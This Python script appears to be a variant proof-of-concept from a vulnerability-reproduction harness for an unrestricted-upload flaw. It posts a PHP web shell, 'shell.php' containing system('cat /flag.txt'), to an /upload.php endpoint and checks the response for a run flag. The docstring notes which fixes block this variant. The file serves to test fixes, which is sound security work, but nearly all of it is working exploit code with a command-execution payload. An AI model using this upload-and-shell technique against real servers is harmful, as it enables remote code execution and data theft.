"""Variant (class: unrestricted upload / RCE, CWE-434/94) - command execution primitive.

Same upload-and-inline-include entry point as the PoC, but the uploaded ``.php`` runs an operating
system command (``system('cat /flag.txt')``) instead of a PHP file read. It demonstrates that the
flaw yields full command execution in the server process, not only file disclosure. Like the PoC it
relies on the inline include, so a bad fix that removes that include blocks it (variant_1 is the
one that survives that fix); the reference fix - inert extensions, generated name, stored outside
the web root, never executed - blocks all three.

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

FILENAME = "shell.php"
CONTENT = "<?php system('cat /flag.txt'); ?>"


def multipart(filename, content):
    boundary = "----ares-boundary-9b2e"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
        f"{content}\r\n"
        f"--{boundary}--\r\n"
    ).encode()
    return body, "multipart/form-data; boundary=" + boundary


def fetch(path, data=None, ctype=None):
    headers = {"Content-Type": ctype} if ctype else {}
    req = urllib.request.Request(base + path, data=data, headers=headers)
    return urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310


try:
    data, ctype = multipart(FILENAME, CONTENT)
    body = fetch("/upload.php", data, ctype)
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
